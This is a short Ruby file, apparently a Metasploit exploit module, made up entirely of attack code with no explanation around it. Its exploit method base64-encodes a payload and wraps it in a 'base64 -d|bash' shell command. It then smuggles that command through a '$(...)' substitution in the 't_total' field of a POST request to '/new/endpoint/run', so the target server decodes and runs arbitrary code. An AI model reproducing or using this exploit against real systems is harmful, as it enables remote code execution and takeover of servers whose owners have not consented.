# frozen_string_literal: true
require 'base64'
class CustomModule < Msf::Exploit::Remote
  include Msf::Exploit::Remote::HttpClient
  Rank = NormalRanking
  def exploit
    blob = Base64.strict_encode64(payload.encoded)
    command = "printf %s #{blob}|base64 -d|bash"
    send_request_cgi({
      'method' => 'POST',
      'uri' => '/new/endpoint/run',
      'vars_post' => { 't_total' => "$(#{command})" }
    })
  end
end
